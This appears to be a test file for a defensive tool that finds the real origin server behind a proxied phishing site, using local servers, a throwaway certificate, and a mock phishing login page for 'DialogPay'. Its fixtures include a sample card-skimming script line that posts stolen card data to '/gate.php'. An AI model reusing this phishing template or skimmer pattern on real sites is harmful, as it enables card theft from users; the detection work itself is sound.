import net from "node:net";

import { afterAll, beforeAll, describe, expect, test } from "bun:test";

import { requestAtAddress, type AddressRequest } from "../../network/at_address";
import type { ContentReference } from "../../liveness/content";
import { sha256Hex } from "../../util/hash";
import { htmlFingerprints } from "../../website/page_fingerprint";
import { proveOrigin, type OriginProofDependencies } from "./proof";
import { presentedCertificate } from "./sweep";

/** A self-signed certificate for dialogpay.com and dialogpay.net (as in trusted_certificate.test.ts). */
const KEY = `-----BEGIN PRIVATE KEY-----
MIGHAgEAMBMGByqGSM49AgEGCCqGSM49AwEHBG0wawIBAQQgvwzz6mo1M430XD5j
CUBm5hquz9USDMwmiLedUzNDUiahRANCAARso1wW7oociz6uIZWYayVGcqsln2fN
P8rld8HJ4gVml36XVMBt0akwC24Y5EIfmBJ8t0Gb4U7rABIRF2VUIAHO
-----END PRIVATE KEY-----`;
const CERTIFICATE = `-----BEGIN CERTIFICATE-----
MIIBjzCCATWgAwIBAgIUciSW5PLG+1QqmY7ZiyQ5g4ibWVEwCgYIKoZIzj0EAwIw
GDEWMBQGA1UEAwwNZGlhbG9ncGF5LmNvbTAgFw0yNjExMzAwODM1MTdaGA8yMTI2
MTEwNjA4MzUxN1owGDEWMBQGA1UEAwwNZGlhbG9ncGF5LmNvbTBZMBMGByqGSM49
AgEGCCqGSM49AwEHA0IABGyjXBbuihyLPq4hlZhrJUZyqyWfZ80/yuV3wcniBWaX
fpdUwG3RqTALbhjkQh+YEny3QZvhTusAEhEXZVQgAc6jWzBZMB0GA1UdDgQWBBTz
q+XmjXWpLXqUfzIzi5QfFu4XxzAPBgNVHRMBAf8EBTADAQH/MCcGA1UdEQQgMB6C
DWRpYWxvZ3BheS5jb22CDWRpYWxvZ3BheS5uZXQwCgYIKoZIzj0EAwIDSAAwRQIh
ALglIDRcdA22yJ+u7o3c3ua0TGV+7IyqM+n6g0wcNjK9AiBmsYNOOzAN0HZuDo0B
cC2sqZe57roUQ7DWPuAok6n1Ng==
-----END CERTIFICATE-----`;

const DOMAIN = "dialogpay.com";
const kitPage = (host: string, words = "Sign in to DialogPay to confirm your card") => `<!doctype html><html><head><title>DialogPay</title></head><body>${Array.from({ length: 40 }, (_, index) => `<div class="row"><label>${words} ${index} on ${host}</label><input name="f${index}"></div>`).join("")}</body></html>`;
const KIT_JS = Buffer.from("window.__kit = function steal(card) { fetch('/gate.php', { method: 'POST', body: card }); };\n".repeat(30));

/** What the case captured of https://dialogpay.com/login: its page and its kit script. */
const reference: ContentReference = {
	served: [htmlFingerprints(kitPage(DOMAIN), `https://${DOMAIN}/login`)],
	rendered: [],
	kitFiles: [{ sha256: sha256Hex(KIT_JS), kind: "script", url: `https://${DOMAIN}/assets/kit.js?v=3`, size: KIT_JS.byteLength }],
	payloads: [],
};

/** How each test's origin answers; `hosts` records the Host header of every request. */
type Behaviour = (path: string, host: string) => Response;
const hosts: string[] = [];
let behaviour: { https?: Behaviour; http?: Behaviour } = {};
const serve = (scheme: "https" | "http") => (request: Request) => {
	const host = request.headers.get("host") ?? "";
	hosts.push(`${scheme} ${host}`);
	const answer = behaviour[scheme];
	return answer ? answer(new URL(request.url).pathname + new URL(request.url).search, host) : new Response("closed", { status: 503 });
};
let httpsServer: ReturnType<typeof Bun.serve>;
let httpServer: ReturnType<typeof Bun.serve>;

beforeAll(() => {
	httpsServer = Bun.serve({ port: 0, hostname: "127.0.0.1", tls: { key: KEY, cert: CERTIFICATE }, fetch: serve("https") });
	httpServer = Bun.serve({ port: 0, hostname: "127.0.0.1", fetch: serve("http") });
});
afterAll(() => {
	httpsServer.stop(true);
	httpServer.stop(true);
});

/** Requests to the candidate 203.0.113.7 reach the local servers; the scheme picks the port. */
const local: OriginProofDependencies = {
	request: (request: AddressRequest) => {
		if (request.ip !== "203.0.113.7") return Promise.resolve(undefined);
		const server = request.scheme === "https" ? httpsServer : httpServer;
		if (!behaviour[request.scheme]) return Promise.resolve(undefined);
		return requestAtAddress({ ...request, ip: "127.0.0.1", port: server.port! });
	},
	probe: (ip, name, timeoutMs, options) => presentedCertificate(ip === "203.0.113.7" ? "127.0.0.1" : ip, name, timeoutMs, { ...options, port: httpsServer.port! }),
};

const html = (body: string, headers: Record<string, string> = {}) => new Response(body, { headers: { "content-type": "text/html", server: "nginx", ...headers } });
const prove = (overrides: Partial<Parameters<typeof proveOrigin>[0]> = {}) => proveOrigin({ ip: "203.0.113.7", domain: DOMAIN, url: `https://${DOMAIN}/`, reference, ...overrides }, local);

describe("origin proof", () => {
	test("an address that serves the captured page for the site's name, after its own redirect, is the origin, with its certificate", async () => {
		hosts.length = 0;
		behaviour = {
			https: (path, host) => host !== DOMAIN
				? html("default vhost")
				: path === "/" ? new Response(null, { status: 302, headers: { location: "/login" } })
				: path === "/login" ? html(kitPage(DOMAIN))
				: path === "/assets/kit.js?v=3" ? new Response(KIT_JS)
				: new Response("not found", { status: 404 }),
		};
		const proof = await prove();
		expect(hosts.every((entry) => entry === `https ${DOMAIN}`)).toBeTrue();
		expect(proof).toMatchObject({
			ip: "203.0.113.7",
			scheme: "https",
			url: `https://${DOMAIN}/login`,
			status: 200,
			responseSha256: sha256Hex(kitPage(DOMAIN)),
			server: "nginx",
			certificate: { names: ["dialogpay.com", "dialogpay.net"] },
		});
		expect(proof!.matches.map(({ kind }) => kind).sort()).toEqual(["kit_file", "page_body", "page_structure"]);
		expect(proof!.matches.find(({ kind }) => kind === "kit_file")).toEqual({ kind: "kit_file", sha256: sha256Hex(KIT_JS), url: `https://${DOMAIN}/assets/kit.js?v=3` });
	});

	test("the same template with other words is the origin by its structure only", async () => {
		behaviour = { https: () => html(kitPage(DOMAIN, "Verify your DialogPay wallet now")) };
		const proof = await prove();
		expect(proof!.matches.map(({ kind }) => kind)).toEqual(["page_structure"]);
	});

	test("an origin reached only over plain HTTP (a proxy's flexible mode) proves itself there, without a certificate", async () => {
		behaviour = { http: () => html(kitPage(DOMAIN)) };
		const proof = await prove();
		expect(proof).toMatchObject({ scheme: "http", url: `http://${DOMAIN}/` });
		expect(proof!.certificate).toBeUndefined();
	});

	test("a kit file alone proves the server holds the site, when its page differs (a cloaked decoy)", async () => {
		behaviour = { https: (path) => (path.startsWith("/assets/kit.js") ? new Response(KIT_JS) : html("<html><body>Welcome to nginx!</body></html>")) };
		const proof = await prove();
		expect(proof!.matches.map(({ kind }) => kind)).toEqual(["kit_file"]);
	});

	test("an answer through a proxy never counts, even with the captured content", async () => {
		for (const headers of [{ "cf-ray": "8f00aa-FRA" }, { server: "cloudflare" }, { server: "QRATOR" }, { server: "ddos-guard" }] as Array<Record<string, string>>) {
			behaviour = { https: (path) => (path.startsWith("/assets") ? new Response(KIT_JS, { headers }) : html(kitPage(DOMAIN), headers)), http: () => html(kitPage(DOMAIN), headers) };
			expect(await prove()).toBeUndefined();
		}
	});

	test("an address serving anything else is not the origin: another site, an error, a redirect off the site", async () => {
		const pages: Behaviour[] = [
			// Another kit: other markup, however phishy.
			() => html(`<html><body>${Array.from({ length: 50 }, (_, index) => `<p><span>Log in to your bank ${index}</span></p>`).join("")}</body></html>`),
			(path) => (path.startsWith("/assets") ? new Response("console.log('another kit')") : html("<html><body>It works!</body></html>")),
			() => new Response("bad gateway", { status: 502 }),
			() => new Response(null, { status: 302, headers: { location: `https://elsewhere.example/` } }),
		];
		for (const page of pages) {
			behaviour = { https: page, http: page };
			expect(await prove()).toBeUndefined();
		}
	});

	test("a redirect loop on the address ends without an answer", async () => {
		behaviour = { https: (path) => new Response(null, { status: 302, headers: { location: path === "/a" ? "/b" : "/a" } }) };
		expect(await prove()).toBeUndefined();
	});

	test("an address that does not answer at all is not the origin", async () => {
		behaviour = {};
		expect(await prove()).toBeUndefined();
		expect(await prove({ ip: "198.51.100.1" })).toBeUndefined();
	});

	test("a cancelled proof stops before asking", async () => {
		behaviour = { https: () => html(kitPage(DOMAIN)) };
		const controller = new AbortController();
		controller.abort(new Error("job deadline"));
		await expect(prove({ signal: controller.signal })).rejects.toThrow("job deadline");
	});

	test("requestAtAddress bounds stalled connections by wall-clock timeoutMs", async () => {
		const sockets: net.Socket[] = [];
		const silent = net.createServer((socket) => {
			sockets.push(socket);
		});
		await new Promise<void>((resolve) => silent.listen(0, "127.0.0.1", resolve));
		const { port } = silent.address() as net.AddressInfo;
		try {
			for (const scheme of ["https", "http"] as const) {
				const started = Date.now();
				const answer = await requestAtAddress({ ip: "127.0.0.1", port, host: DOMAIN, scheme, path: "/", timeoutMs: 150, maxBytes: 1024 });
				expect(answer).toBeUndefined();
				expect(Date.now() - started).toBeLessThan(1_000);
			}
		} finally {
			for (const socket of sockets) socket.destroy();
			await new Promise<void>((resolve) => silent.close(() => resolve()));
		}
	});
});
